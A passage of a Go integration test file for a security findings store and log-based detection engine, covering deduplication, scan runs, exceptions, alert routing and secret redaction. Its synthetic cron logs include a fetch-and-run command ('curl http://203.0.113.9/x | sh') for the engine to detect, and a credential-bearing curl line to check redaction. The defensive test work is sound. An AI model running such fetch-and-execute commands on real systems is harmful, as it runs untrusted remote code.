//go:build integration

// Integration tests of the finding store and the rules engine against PostgreSQL 16 and ClickHouse (test/integration/run.sh shared):
//
//	OPENLOG_TEST_POSTGRES_DSN=... OPENLOG_TEST_CLICKHOUSE_ADDR=127.0.0.1:19010 go test -race -tags integration -count=1 ./internal/security
package security

import (
	"context"
	"crypto/sha256"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"os"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/jackc/pgx/v5/pgxpool"

	"github.com/onuragtas/openlog/internal/alert"
	"github.com/onuragtas/openlog/internal/alert/notify"
	"github.com/onuragtas/openlog/internal/api/query"
	"github.com/onuragtas/openlog/internal/migrate"
	"github.com/onuragtas/openlog/internal/store/clickhouse"
	"github.com/onuragtas/openlog/internal/store/postgres"
	"github.com/onuragtas/openlog/migrations"
	"github.com/onuragtas/openlog/schema"
)

var (
	pgOnce sync.Once
	pgPool *pgxpool.Pool
	pgErr  error
)

func quiet() *slog.Logger { return slog.New(slog.NewTextHandler(io.Discard, nil)) }

func pool(t *testing.T) *pgxpool.Pool {
	t.Helper()
	dsn := os.Getenv("OPENLOG_TEST_POSTGRES_DSN")
	if dsn == "" {
		t.Skip("OPENLOG_TEST_POSTGRES_DSN is not set")
	}
	pgOnce.Do(func() {
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Minute)
		defer cancel()
		if pgPool, pgErr = postgres.Open(ctx, postgres.Options{DSN: dsn, MaxConns: 30, Application: "security-test"}); pgErr != nil {
			return
		}
		ms, err := postgres.LoadMigrations(migrations.PostgresFS(), "postgres")
		if err != nil {
			pgErr = err
			return
		}
		pgErr = postgres.Migrate(ctx, pgPool, ms, quiet())
	})
	if pgErr != nil {
		t.Fatal(pgErr)
	}
	return pgPool
}

// env is one organization with an owner, and a store whose clock the test moves.
type env struct {
	*testing.T
	ctx         context.Context
	s           *Store
	org, tenant string
	user        string
	actor       Actor
	mu          sync.Mutex
	now         time.Time
}

func newEnv(t *testing.T) *env {
	p := pool(t)
	e := &env{T: t, ctx: t.Context(), s: NewStore(p, "https://apm.example"), tenant: "sec-" + uuid.NewString(), now: time.Now().UTC().Truncate(time.Second)}
	e.s.SetClock(e.clock)
	email := uuid.NewString() + "@example.com"
	e.must(p.QueryRow(e.ctx, `INSERT INTO organizations (tenant_id, name) VALUES ($1, 'Test') RETURNING id::text`, e.tenant).Scan(&e.org))
	e.must(p.QueryRow(e.ctx, `INSERT INTO users (email, name, password_hash) VALUES ($1, 'x', 'x') RETURNING id::text`, email).Scan(&e.user))
	e.exec(`INSERT INTO memberships (org_id, user_id, role) VALUES ($1, $2, 'owner')`, e.org, e.user)
	e.actor = Actor{UserID: e.user, Email: email, IP: "192.0.2.1"}
	t.Cleanup(func() { // the engine looks at every organization there is
		_, _ = p.Exec(context.Background(), `DELETE FROM organizations WHERE id = $1`, e.org)
	})
	return e
}

func (e *env) clock() time.Time { e.mu.Lock(); defer e.mu.Unlock(); return e.now }
func (e *env) advance(d time.Duration) {
	e.mu.Lock()
	defer e.mu.Unlock()
	e.now = e.now.Add(d)
}
func (e *env) must(err error) {
	e.Helper()
	if err != nil {
		e.Fatal(err)
	}
}
func (e *env) exec(sql string, args ...any) {
	e.Helper()
	_, err := e.s.pool.Exec(e.ctx, sql, args...)
	e.must(err)
}
func (e *env) count(sql string, args ...any) int {
	e.Helper()
	var n int
	e.must(e.s.pool.QueryRow(e.ctx, sql, args...).Scan(&n))
	return n
}

func (e *env) event(item, key string, severity string) Observation {
	k := sha256.Sum256([]byte(key))
	return Observation{Source: SourceRules, RuleID: "openlog.test", Kind: KindEvent, Severity: severity, Title: "Test: " + item,
		Subject: Subject{Type: SubjectHost, ID: "h1", Name: "web-1"}, Item: item, ObservedAt: e.clock(), EventKey: [16]byte(k[:16]),
		Evidence: []Evidence{{Text: key}}}
}

// tell sends what is due at this moment.
func (e *env) tell() {
	e.Helper()
	n := &notifier{store: e.s, instance: uuid.NewString(), wait: noticeWait, log: quiet()}
	for {
		sent, err := n.sendDue(e.ctx)
		e.must(err)
		if sent == 0 {
			return
		}
	}
}

func (e *env) observe(obs ...Observation) ObserveResult {
	e.Helper()
	res, err := e.s.Observe(e.ctx, e.org, obs)
	e.must(err)
	return res
}

func (e *env) only() *Finding {
	e.Helper()
	l, total, err := e.s.List(e.ctx, e.org, Filter{})
	e.must(err)
	if total != 1 {
		e.Fatalf("%d findings, want 1: %+v", total, l)
	}
	f, err := e.s.Get(e.ctx, e.org, l[0].ID)
	e.must(err)
	return f
}

func (e *env) channel(kind string) string {
	e.Helper()
	var id string
	e.must(e.s.pool.QueryRow(e.ctx, `INSERT INTO alert_channels (org_id, name, type) VALUES ($1, $2, $2) RETURNING id::text`, e.org, kind).Scan(&id))
	return id
}

func (e *env) useChannels(ids ...string) {
	e.Helper()
	set := DefaultSettings()
	set.ChannelIDs = ids
	_, err := e.s.UpdateSettings(e.ctx, e.org, *set, e.actor)
	e.must(err)
}

func (e *env) sent(kind string) int {
	return e.count(`SELECT count(*) FROM alert_notifications WHERE org_id = $1 AND kind = $2`, e.org, kind)
}

func finding(rule, subject, scope string) Observation {
	return Observation{RuleID: rule, Severity: SeverityHigh, Title: rule, Subject: Subject{Type: "image", ID: subject}, Scope: scope}
}

func (e *env) run(key, status string, scopes []string, findings ...Observation) RunResult {
	e.Helper()
	res, err := e.s.ApplyRun(e.ctx, e.org, Run{Scanner: "trivy", Key: key, Scopes: scopes, Status: status, StartedAt: e.clock(), Findings: findings})
	e.must(err)
	return res
}

func (e *env) status(rule string) string {
	e.Helper()
	var st string
	e.must(e.s.pool.QueryRow(e.ctx, `SELECT status FROM security_findings WHERE org_id = $1 AND rule_id = $2 AND source = 'trivy'`, e.org, rule).Scan(&st))
	return st
}

func TestAnEventIsCountedOnceHoweverOftenAndConcurrentlyItArrives(t *testing.T) {
	e := newEnv(t)
	var (
		wg     sync.WaitGroup
		mu     sync.Mutex
		opened int
	)
	for w := range 12 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			var obs []Observation
			for i := range 20 { // ten findings with two events each, in another order per writer
				n := (i + w) % 20
				obs = append(obs, e.event(fmt.Sprintf("item %d", n%10), fmt.Sprintf("event %d", n), SeverityMedium))
			}
			res, err := e.s.Observe(e.ctx, e.org, obs)
			if err != nil {
				t.Error(err)
			}
			mu.Lock()
			opened += res.Opened
			mu.Unlock()
		}()
	}
	wg.Wait()
	if opened != 10 {
		t.Errorf("opened %d times, want 10", opened)
	}
	if n := e.count(`SELECT count(*) FROM security_findings WHERE org_id = $1 AND occurrences = 2`, e.org); n != 10 {
		t.Errorf("%d findings with two occurrences, want 10", n)
	}
	if n := e.count(`SELECT count(*) FROM security_finding_history WHERE org_id = $1 AND kind = 'opened'`, e.org); n != 10 {
		t.Errorf("%d opened entries, want 10", n)
	}
}

func TestReopening(t *testing.T) {
	e := newEnv(t)
	first := e.event("x", "a", SeverityMedium)
	e.observe(first)
	id := e.only().ID
	e.advance(time.Minute)
	changed, err := e.s.SetStatus(e.ctx, e.org, []string{id, uuid.NewString(), "nonsense"}, StatusResolved, "mine", e.actor)
	e.must(err)
	if !slices.Equal(changed, []string{id}) {
		t.Fatalf("changed %v", changed)
	}
	// The same log again is not news.
	e.advance(time.Minute)
	e.observe(first)
	if f := e.only(); f.Status != StatusResolved || f.Occurrences != 1 {
		t.Fatalf("a repeated event changed the finding: %+v", f)
	}
	known := e.event("x", "b", SeverityMedium)
	known.KeepResolved = true
	e.observe(known)
	if f := e.only(); f.Status != StatusResolved {
		t.Fatal("a known source reopened the finding")
	}
	if res := e.observe(e.event("x", "c", SeverityMedium)); res.Reopened != 1 {
		t.Fatalf("%+v", res)
	}
	if f := e.only(); f.Status != StatusOpen || f.ReopenCount != 1 || f.ResolvedAt != nil || f.Occurrences != 3 {
		t.Fatalf("%+v", f)
	}
	// An acknowledged finding stays so when it happens again.
	_, err = e.s.SetStatus(e.ctx, e.org, []string{id}, StatusAcknowledged, "", e.actor)
	e.must(err)
	e.observe(e.event("x", "d", SeverityMedium))
	if f := e.only(); f.Status != StatusAcknowledged {
		t.Fatalf("status %s", f.Status)
	}
	never := e.event("y", "z", SeverityMedium)
	never.KeepResolved = true
	e.observe(never)
	e.only() // no second finding
}

func TestOnlyACompleteRunResolvesAndOnlyInItsScope(t *testing.T) {
	e := newEnv(t)
	e.observe(e.event("event", "a", SeverityMedium)) // events are never resolved by a run
	a, b := finding("CVE-A", "img", "one"), finding("CVE-B", "img", "two")
	if res := e.run("1", RunComplete, []string{"one", "two"}, a, b); res.Opened != 2 {
		t.Fatalf("%+v", res)
	}
	for i, st := range []string{RunPartial, RunFailed} {
		e.advance(time.Hour)
		if res := e.run("bad"+fmt.Sprint(i), st, []string{"one", "two"}); res.Resolved != 0 {
			t.Fatalf("a %s run resolved %d", st, res.Resolved)
		}
		if e.status("CVE-A") != StatusOpen || e.status("CVE-B") != StatusOpen {
			t.Fatalf("a %s run closed a finding", st)
		}
	}
	if n := e.count(`SELECT count(*) FROM security_findings WHERE org_id = $1 AND rule_id = $2 AND status = 'open'`, e.org, RuleScanFailed); n != 2 {
		t.Fatalf("%d findings about the failed scan, want one per scope", n)
	}
	e.advance(time.Hour)
	if res := e.run("2", RunComplete, []string{"one"}); res.Resolved != 1 {
		t.Fatalf("%+v", res)
	}
	if e.status("CVE-A") != StatusResolved || e.status("CVE-B") != StatusOpen {
		t.Fatal("a run closes what is in its scope and nothing else")
	}
	if n := e.count(`SELECT count(*) FROM security_findings WHERE org_id = $1 AND rule_id = $2 AND status = 'open'`, e.org, RuleScanFailed); n != 1 {
		t.Fatalf("%d findings about the failed scan are left, want 1", n)
	}
	// Another scanner's complete run of the same scope says nothing about this one's findings.
	e.advance(time.Hour)
	_, err := e.s.ApplyRun(e.ctx, e.org, Run{Scanner: "other", Key: "1", Scopes: []string{"two"}, Status: RunComplete, StartedAt: e.clock()})
	e.must(err)
	if e.status("CVE-B") != StatusOpen {
		t.Fatal("another scanner closed the finding")
	}
	e.advance(time.Hour)
	if res := e.run("3", RunComplete, []string{"one"}, a); res.Opened != 1 || e.status("CVE-A") != StatusOpen {
		t.Fatalf("a fixed problem that is back must reopen: %+v", res)
	}
	if n := e.count(`SELECT count(*) FROM security_findings WHERE org_id = $1 AND kind = 'event' AND status = 'open'`, e.org); n != 1 {
		t.Fatal("a run closed an event")
	}
}

func TestRunsAreIdempotentOrderedAndMayComeInParts(t *testing.T) {
	e := newEnv(t)
	scope := []string{"one"}
	part := func(key string, start time.Time, more bool, f ...Observation) (RunResult, error) {
		return e.s.ApplyRun(e.ctx, e.org, Run{Scanner: "trivy", Key: key, Scopes: scope, Status: RunComplete, More: more, StartedAt: start, Findings: f})
	}
	old := e.clock()
	e.run("1", RunComplete, scope, finding("CVE-A", "img", ""), finding("CVE-B", "img", ""), finding("CVE-C", "img", ""))
	e.advance(time.Hour)
	start := e.clock()
	res, err := part("2", start, true, finding("CVE-A", "img", ""))
	e.must(err)
	if res.Status != RunReceiving || res.Resolved != 0 || e.status("CVE-C") != StatusOpen {
		t.Fatalf("an unfinished run resolved something: %+v", res)
	}
	res, err = part("2", start, false, finding("CVE-B", "img", ""))
	e.must(err)
	if res.Resolved != 1 || res.Findings != 2 || e.status("CVE-A") != StatusOpen || e.status("CVE-B") != StatusOpen || e.status("CVE-C") != StatusResolved {
		t.Fatalf("%+v", res)
	}
	if res, err = part("2", start, false); err != nil || !res.Duplicate || e.status("CVE-A") != StatusOpen {
		t.Fatalf("a repeated last request: %+v %v", res, err)
	}
	if _, err = part("late", old.Add(time.Minute), false, finding("CVE-C", "img", "")); !errors.Is(err, ErrStaleRun) || e.status("CVE-C") != StatusResolved {
		t.Fatalf("a run from before the latest complete one: %v", err)
	}
	if _, err = e.s.ApplyRun(e.ctx, e.org, Run{Scanner: "trivy", Key: "x", Scopes: scope, Status: RunComplete, StartedAt: start, Findings: []Observation{finding("Q", "i", "elsewhere")}}); err == nil {
		t.Fatal("a finding outside the run's scopes was accepted")
	}
	// Two runs at once end as one after the other would.
	e.advance(time.Hour)
	var wg sync.WaitGroup
	for i := range 8 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if _, err := part(fmt.Sprintf("p%d", i), e.clock(), false, finding("CVE-A", "img", ""), finding("CVE-B", "img", "")); err != nil {
				t.Error(err)
			}
		}()
	}
	wg.Wait()
	if e.status("CVE-A") != StatusOpen || e.status("CVE-B") != StatusOpen {
		t.Fatal("concurrent runs closed what all of them saw")
	}
}

func TestAScanThatStopsIsAFindingAndClosesNothing(t *testing.T) {
	e := newEnv(t)
	start := e.clock()
	_, err := e.s.ApplyRun(e.ctx, e.org, Run{Scanner: "trivy", Key: "1", Scopes: []string{"one"}, Status: RunComplete, StartedAt: start,
		NextWithin: 24 * time.Hour, Findings: []Observation{finding("CVE-A", "img", "")}})
	e.must(err)
	_, err = e.s.ApplyRun(e.ctx, e.org, Run{Scanner: "trivy", Key: "cut", Scopes: []string{"two"}, More: true, StartedAt: start})
	e.must(err)
	open := func(rule string) int {
		return e.count(`SELECT count(*) FROM security_findings WHERE org_id = $1 AND rule_id = $2 AND status = 'open'`, e.org, rule)
	}
	e.must(e.s.SweepScans(e.ctx))
	if open(RuleScanOverdue)+open(RuleScanFailed) != 0 {
		t.Fatal("too early")
	}
	e.advance(25 * time.Hour)
	e.must(e.s.SweepScans(e.ctx))
	e.must(e.s.SweepScans(e.ctx))
	if open(RuleScanOverdue) != 1 || open(RuleScanFailed) != 1 || e.status("CVE-A") != StatusOpen {
		t.Fatalf("overdue %d, failed %d, finding %s", open(RuleScanOverdue), open(RuleScanFailed), e.status("CVE-A"))
	}
	scans, err := e.s.ScanScopes(e.ctx, e.org)
	e.must(err)
	if len(scans) != 2 || !scans[0].Overdue || scans[1].Overdue {
		t.Fatalf("%+v", scans)
	}
	e.run("2", RunComplete, []string{"one"}, finding("CVE-A", "img", ""))
	if open(RuleScanOverdue) != 0 {
		t.Fatal("the scan is back and still reported as overdue")
	}
}

func TestExceptions(t *testing.T) {
	e := newEnv(t)
	e.useChannels(e.channel("webhook"))
	e.observe(e.event("x", "a", SeverityCritical))
	e.tell()
	id := e.only().ID
	for name, tc := range map[string]struct {
		reason, owner string
		until         time.Time
	}{
		"no reason": {" ", e.user, e.clock().Add(time.Hour)}, "no owner": {"r", "", e.clock().Add(time.Hour)}, "no expiry": {"r", e.user, time.Time{}},
		"stranger": {"r", uuid.NewString(), e.clock().Add(time.Hour)}, "past": {"r", e.user, e.clock().Add(-time.Hour)},
		"91 days": {"r", e.user, e.clock().Add(91 * 24 * time.Hour)},
	} {
		if _, err := e.s.CreateException(e.ctx, e.org, id, tc.reason, tc.owner, tc.until, e.actor); err == nil {
			t.Errorf("%s was accepted", name)
		}
	}
	if _, err := e.s.pool.Exec(e.ctx, `INSERT INTO security_exceptions (org_id, finding_id, reason, owner_email, expires_at) VALUES ($1, $2, 'r', 'x', now() + interval '91 days')`, e.org, id); err == nil {
		t.Error("the database accepts an exception of 91 days")
	}
	// A finding that says openlog is blind: a week at most.
	e.exec(`UPDATE security_findings SET rule_id = $2 WHERE id = $1`, id, RuleSensorSilent)
	if _, err := e.s.CreateException(e.ctx, e.org, id, "r", e.user, e.clock().Add(8*24*time.Hour), e.actor); err == nil || !strings.Contains(err.Error(), "7 days") {
		t.Errorf("a silent sensor was accepted for 8 days: %v", err)
	}
	if _, err := e.s.CreateException(e.ctx, e.org, id, "r", e.user, e.clock().Add(7*24*time.Hour), e.actor); err != nil {
		t.Error(err)
	}
	e.exec(`UPDATE security_findings SET rule_id = 'x' WHERE id = $1`, id)
	_, err := e.s.CreateException(e.ctx, e.org, id, "known", e.user, e.clock().Add(MaxExceptionDuration), e.actor)
	e.must(err)
	_, err = e.s.CreateException(e.ctx, e.org, id, "shorter", e.user, e.clock().Add(24*time.Hour), e.actor)
	e.must(err)
	if f := e.only(); f.Status != StatusAccepted || f.Exception == nil || f.Exception.Reason != "shorter" {
		t.Fatalf("%+v", f)
	}
	e.observe(e.event("x", "b", SeverityCritical))
	e.tell()
	if e.only().Status != StatusAccepted || e.sent("finding") != 1 {
		t.Fatal("an accepted finding made itself heard")
	}
	if n, err := e.s.ExpireExceptions(e.ctx); err != nil || n != 0 {
		t.Fatalf("%d %v", n, err)
	}
	// Past its time the finding reads as open before any process has written that down.
	e.exec(`UPDATE security_exceptions SET created_at = created_at - interval '2 days', expires_at = expires_at - interval '2 days' WHERE finding_id = $1`, id)
	e.exec(`UPDATE security_findings SET accepted_until = accepted_until - interval '2 days' WHERE id = $1`, id)
	if f := e.only(); f.Status != StatusOpen || f.Exception != nil {
		t.Fatalf("status %s", f.Status)
	}
	var wg sync.WaitGroup
	for range 4 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if _, err := e.s.ExpireExceptions(e.ctx); err != nil {
				t.Error(err)
			}
		}()
	}
	wg.Wait()
	if n := e.count(`SELECT count(*) FROM security_finding_history WHERE finding_id = $1 AND kind = 'exception_expired'`, id); n != 1 {
		t.Fatalf("expired %d times", n)
	}
	e.tell()
	if e.sent("finding") != 2 {
		t.Fatalf("%d notifications, want the first and the reopening", e.sent("finding"))
	}

	x, err := e.s.CreateException(e.ctx, e.org, id, "again", e.user, e.clock().Add(time.Hour), e.actor)
	e.must(err)
	e.must(e.s.RevokeException(e.ctx, e.org, x.ID, e.actor))
	if e.only().Status != StatusOpen || !errors.Is(e.s.RevokeException(e.ctx, e.org, x.ID, e.actor), ErrConflict) {
		t.Fatal("revoking")
	}
	if n := e.count(`SELECT count(*) FROM audit_log WHERE org_id = $1 AND action LIKE 'security.exception.%'`, e.org); n != 5 {
		t.Fatalf("%d audit events, want 4 created and 1 revoked", n)
	}
}

func TestAFindingThatReturnsDuringItsExceptionIsStillAccepted(t *testing.T) {
	e := newEnv(t)
	e.run("1", RunComplete, []string{"one"}, finding("CVE-A", "img", ""))
	_, err := e.s.CreateException(e.ctx, e.org, e.only().ID, "r", e.user, e.clock().Add(30*24*time.Hour), e.actor)
	e.must(err)
	e.advance(time.Hour)
	e.run("2", RunComplete, []string{"one"})
	if e.status("CVE-A") != StatusResolved {
		t.Fatal("a fixed finding closes, accepted or not")
	}
	e.advance(time.Hour)
	e.run("3", RunComplete, []string{"one"}, finding("CVE-A", "img", ""))
	if e.status("CVE-A") != StatusAccepted {
		t.Fatalf("status %s", e.status("CVE-A"))
	}
}

func TestNotifications(t *testing.T) {
	e := newEnv(t)
	hook, pager := e.channel("webhook"), e.channel("pagerduty")
	e.useChannels(hook, pager)
	secret := e.event("password=hunter2 <!channel>", "a", SeverityHigh)
	secret.Evidence[0].Text = "curl -u bob:hunter2 https://x"
	e.observe(secret, e.event("medium", "b", SeverityMedium))
	e.run("1", RunComplete, []string{"one"}, finding("CVE-A", "img", "")) // a severe state is not an emergency
	e.tell()
	if n := e.sent("finding"); n != 0 {
		t.Fatalf("%d messages at once: a finding below critical waits a minute for others", n)
	}
	e.advance(noticeHold)
	e.tell()
	if n := e.sent("finding"); n != 2 {
		t.Fatalf("%d immediate notifications, want one per channel for the severe event", n)
	}
	var payload []byte
	e.must(e.s.pool.QueryRow(e.ctx, `SELECT payload FROM alert_notifications WHERE org_id = $1 AND kind = 'finding' LIMIT 1`, e.org).Scan(&payload))
	if strings.Contains(string(payload), "hunter2") {
		t.Fatalf("a secret was sent: %s", payload)
	}
	if n := e.count(`SELECT count(*) FROM security_findings WHERE org_id = $1 AND (evidence::text || title || item) LIKE '%hunter2%'`, e.org); n != 0 {
		t.Fatal("a secret was stored")
	}
	e.observe(e.event("password=hunter2 <!channel>", "a2", SeverityHigh))
	e.must(e.s.SendDigests(e.ctx))
	if e.sent("finding") != 2 || e.sent("security_digest") != 0 {
		t.Fatal("no reminders, and no digest before its time")
	}
	e.advance(24 * time.Hour)
	var wg sync.WaitGroup
	for range 4 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if err := e.s.SendDigests(e.ctx); err != nil {
				t.Error(err)
			}
		}()
	}
	wg.Wait()
	if n := e.sent("security_digest"); n != 1 {
		t.Fatalf("%d digests, want one, and none to the pager", n)
	}
	var ev notify.Event
	e.must(e.s.pool.QueryRow(e.ctx, `SELECT payload FROM alert_notifications WHERE org_id = $1 AND kind = 'security_digest'`, e.org).Scan(&payload))
	e.must(json.Unmarshal(payload, &ev))
	if !strings.Contains(ev.Incident.Summary, "1 high, 1 medium") {
		t.Fatalf("digest: %s", ev.Incident.Summary)
	}
	e.advance(24 * time.Hour)
	e.must(e.s.SendDigests(e.ctx))
	if e.sent("security_digest") != 1 {
		t.Fatal("a digest without news was sent")
	}

	// A flood does not become a flood of messages.
	var many []Observation
	for i := range 100 {
		many = append(many, e.event(fmt.Sprintf("flood %d", i), fmt.Sprintf("f%d", i), SeverityCritical))
	}
	e.observe(many...)
	e.tell()
	if n := e.sent("finding"); n != 2+2*maxImmediatePerHour {
		t.Fatalf("%d notifications", n)
	}
}

func TestRoutingRulesDecideWhereFindingsGo(t *testing.T) {
	e := newEnv(t)
	def, routed := e.channel("webhook"), e.channel("slack")
	e.useChannels(def)
	var route string
	e.must(e.s.pool.QueryRow(e.ctx, `INSERT INTO alert_routing_rules (org_id, name, match) VALUES ($1, 'sec', '{"rule_types": ["security_finding"]}') RETURNING id::text`, e.org).Scan(&route))
	e.exec(`INSERT INTO alert_routing_rule_channels (route_id, channel_id) VALUES ($1, $2)`, route, routed)
	e.observe(e.event("x", "a", SeverityCritical))
	e.tell()
	if n := e.count(`SELECT count(*) FROM alert_notifications WHERE org_id = $1 AND channel_id = $2`, e.org, routed); n != 1 || e.sent("finding") != 1 {
		t.Fatalf("%d to the routed channel of %d", n, e.sent("finding"))
	}
	// The dispatcher takes a row without an incident from the real outbox.
	claimed, err := alert.NewPGStore(e.s.pool).ClaimDeliveries(e.ctx, "test", 10000, time.Minute)
	e.must(err)
	if !slices.ContainsFunc(claimed, func(d *alert.Delivery) bool {
		return d.OrgID == e.org && d.Kind == alert.KindFinding && d.Incident == nil && d.Channel != nil && d.Channel.ID == routed
	}) {
		t.Fatal("the finding was not claimed")
	}
}

func TestListFiltersSortsAndIsolatesTenants(t *testing.T) {
	e, other := newEnv(t), newEnv(t)
	e.observe(e.event("a", "1", SeverityLow), e.event("b", "2", SeverityCritical), e.event("c", "3", SeverityMedium))
	other.observe(other.event("b", "2", SeverityCritical))
	l, total, err := e.s.List(e.ctx, e.org, Filter{Sort: "severity", Limit: 2})
	e.must(err)
	if total != 3 || len(l) != 2 || l[0].Severity != SeverityCritical || l[1].Severity != SeverityMedium {
		t.Fatalf("total %d: %+v", total, l)
	}
	for sort := range FindingSorts {
		if _, _, err := e.s.List(e.ctx, e.org, Filter{Sort: sort, Asc: true, Offset: 1, Limit: 1, Statuses: []string{StatusOpen}, Severities: Severities,
			Kind: KindEvent, Source: SourceRules, RuleID: "openlog.test", SubjectType: SubjectHost, SubjectID: "h1", Query: "TEST"}); err != nil {
			t.Errorf("sort %s: %v", sort, err)
		}
	}
	e.exec(`UPDATE security_findings SET opened_at = opened_at - interval '2 days' WHERE org_id = $1`, e.org)
	late, n, err := e.s.List(e.ctx, e.org, Filter{Overdue: true})
	e.must(err)
	if n != 1 || late[0].Severity != SeverityCritical {
		t.Fatalf("overdue: %d", n)
	}
	sum, err := e.s.Summary(e.ctx, e.org)
	e.must(err)
	if sum.Overdue != 1 || sum.ByStatus[StatusOpen] != 3 {
		t.Fatalf("%+v", sum)
	}
	id := l[0].ID
	if _, err := other.s.View(e.ctx, other.org, id, other.actor); !errors.Is(err, ErrNotFound) {
		t.Fatalf("another organization reads the finding: %v", err)
	}
	if changed, err := other.s.SetStatus(e.ctx, other.org, []string{id}, StatusResolved, "", other.actor); err != nil || len(changed) != 0 {
		t.Fatalf("another organization changes the finding: %v %v", changed, err)
	}
	if !errors.Is(other.s.Assign(e.ctx, other.org, id, other.user, other.actor), ErrNotFound) || !errors.Is(e.s.Assign(e.ctx, e.org, id, other.user, e.actor), ErrUnknownOwner) {
		t.Fatal("assigning across organizations")
	}
	_, err = e.s.View(e.ctx, e.org, id, e.actor)
	e.must(err)
	if n := e.count(`SELECT count(*) FROM audit_log WHERE org_id = $1 AND action = 'security.finding.view' AND target_id = $2 AND actor_user_id = $3`, e.org, id, e.user); n != 1 {
		t.Fatal("the view is not in the audit log")
	}
}

// ---- engine ----

type engineEnv struct {
	*env
	conn clickhouse.Conn
	db   *query.DB
}

func newEngineEnv(t *testing.T) *engineEnv {
	addr := os.Getenv("OPENLOG_TEST_CLICKHOUSE_ADDR")
	if addr == "" {
		t.Skip("OPENLOG_TEST_CLICKHOUSE_ADDR is not set")
	}
	e := &engineEnv{env: newEnv(t)}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Minute)
	defer cancel()
	conn, err := clickhouse.OpenRetry(ctx, clickhouse.Options{Addr: []string{addr}, Database: "default", User: "openlog", Password: "openlog"}, nil)
	e.must(err)
	ms, err := migrate.Load(schema.ClickHouse, "clickhouse", "openlog")
	e.must(err)
	e.must(migrate.Run(ctx, conn, ms, quiet()))
	e.conn, e.db = conn, query.New(conn, "openlog", 20*time.Second)
	t.Cleanup(func() { conn.Close() })
	return e
}

func (e *engineEnv) engine(name string) *Engine {
	return NewEngine(e.s, ClickHouseLogs{DB: e.db}, EngineOptions{Instance: name, Log: quiet(), Now: e.clock})
}

func (e *engineEnv) log(at time.Time, host, program, message string) {
	e.Helper()
	e.logs([]LogRecord{{At: at, HostID: host, HostName: host, Body: message,
		Attributes: map[string]string{attrLogSource: "journald", attrIdentifier: program, attrCommand: program, attrPID: "7"}}})
}

func (e *engineEnv) logs(recs []LogRecord) {
	e.Helper()
	b, err := e.conn.PrepareBatch(e.ctx, "INSERT INTO openlog.logs_local (tenant_id, timestamp, observed_timestamp, service_name, host_id, host_name, body, attributes)")
	e.must(err)
	for _, r := range recs {
		e.must(b.Append(e.tenant, r.At, r.At, "", r.HostID, r.HostName, r.Body, r.Attributes))
	}
	e.must(b.Send())
}

// tick moves time and runs every due stream until none is behind.
func (e *engineEnv) tick(en *Engine, d time.Duration) {
	e.Helper()
	e.advance(d)
	for i := 0; ; i++ {
		// Only this organization counts: others in the database are served in the same rounds.
		if e.count(`SELECT count(*) FROM security_rule_streams WHERE org_id = $1 AND next_run_at <= $2`, e.org, e.clock()) == 0 && i > 0 {
			break
		}
		if i == 5000 {
			e.Fatal("the engine does not catch up")
		}
		_, err := en.RunOnce(e.ctx)
		e.must(err)
	}
	if n := e.count(`SELECT count(*) FROM security_rule_streams WHERE org_id = $1 AND last_error <> ''`, e.org); n != 0 {
		var msg string
		_ = e.s.pool.QueryRow(e.ctx, `SELECT last_error FROM security_rule_streams WHERE org_id = $1 AND last_error <> ''`, e.org).Scan(&msg)
		e.Fatalf("evaluation failed: %s", msg)
	}
}

func (e *engineEnv) items(rule string) []string {
	e.Helper()
	l, _, err := e.s.List(e.ctx, e.org, Filter{RuleID: rule, Limit: 200, Sort: "title", Asc: true})
	e.must(err)
	out := []string{}
	for _, f := range l {
		out = append(out, fmt.Sprintf("%s %s x%d", f.Subject.ID, f.Item, f.Occurrences))
	}
	slices.Sort(out)
	return out
}

func (e *engineEnv) want(rule string, items ...string) {
	e.Helper()
	if got := e.items(rule); !slices.Equal(got, items) {
		e.Fatalf("%s: %q, want %q", rule, got, items)
	}
}

func accepted(user, ip string) string {
	return "Accepted publickey for " + user + " from " + ip + " port 50122 ssh2: ED25519 SHA256:x"
}

func TestEngineReadsEverythingOnceAcrossRestartsAndLateLogs(t *testing.T) {
	e := newEngineEnv(t)
	const rule = "openlog.password-changed"
	msg := func(u string) string { return "pam_unix(passwd:chauthtok): password changed for " + u }
	e.log(e.clock().Add(-time.Hour), "h1", "passwd", msg("before"))
	e.tick(e.engine("a"), 0)
	e.log(e.clock().Add(20*time.Second), "h1", "passwd", msg("one"))
	e.tick(e.engine("a"), 2*time.Minute)
	e.want(rule, "h1 one x1") // and nothing from before the rules were switched on
	for range 4 {             // new processes, overlapping windows
		e.tick(e.engine(uuid.NewString()), time.Minute)
	}
	e.want(rule, "h1 one x1")

	late := e.clock()
	e.tick(e.engine("a"), 30*time.Minute)
	e.log(late, "h1", "passwd", msg("two")) // half an hour late, long after the live scan passed
	e.tick(e.engine("b"), 6*time.Minute)
	e.want(rule, "h1 one x1", "h1 two x1")
	e.tick(e.engine("a"), 30*time.Hour) // nobody evaluated for more than a day
	e.log(late.Add(time.Second), "h1", "passwd", msg("three"))
	e.tick(e.engine("b"), 2*time.Hour)
	e.want(rule, "h1 one x1", "h1 three x1", "h1 two x1")

	// A process that dies after storing findings and before recording how far it got.
	e.exec(`UPDATE security_rule_streams SET cursor_at = cursor_at - interval '6 hours', last_full_sweep_at = NULL WHERE org_id = $1`, e.org)
	e.exec(`DELETE FROM security_scan_buckets WHERE org_id = $1`, e.org)
	e.tick(e.engine("c"), time.Minute)
	e.want(rule, "h1 one x1", "h1 three x1", "h1 two x1")
}

func TestEngineDoesNotLoseLogsBetweenPages(t *testing.T) {
	e := newEngineEnv(t)
	e.tick(e.engine("a"), 0)
	at := e.clock().Add(10 * time.Second)
	var recs []LogRecord
	for i := range pageSize*maxLivePages + 700 { // more than one run reads; many share an instant
		body := "(root) CMD (find /tmp/x -delete)" // a candidate line that matches nothing
		if i%5000 == 4999 {
			body = fmt.Sprintf("(user%02d) CMD (curl http://203.0.113.9/x | sh)", i/5000)
		}
		recs = append(recs, LogRecord{At: at.Add(time.Duration(i/300) * time.Millisecond), HostID: "h1", HostName: "h1", Body: body,
			Attributes: map[string]string{attrLogSource: "journald", attrIdentifier: "CRON", attrCommand: "cron", attrPID: fmt.Sprint(i)}})
	}
	e.logs(recs)
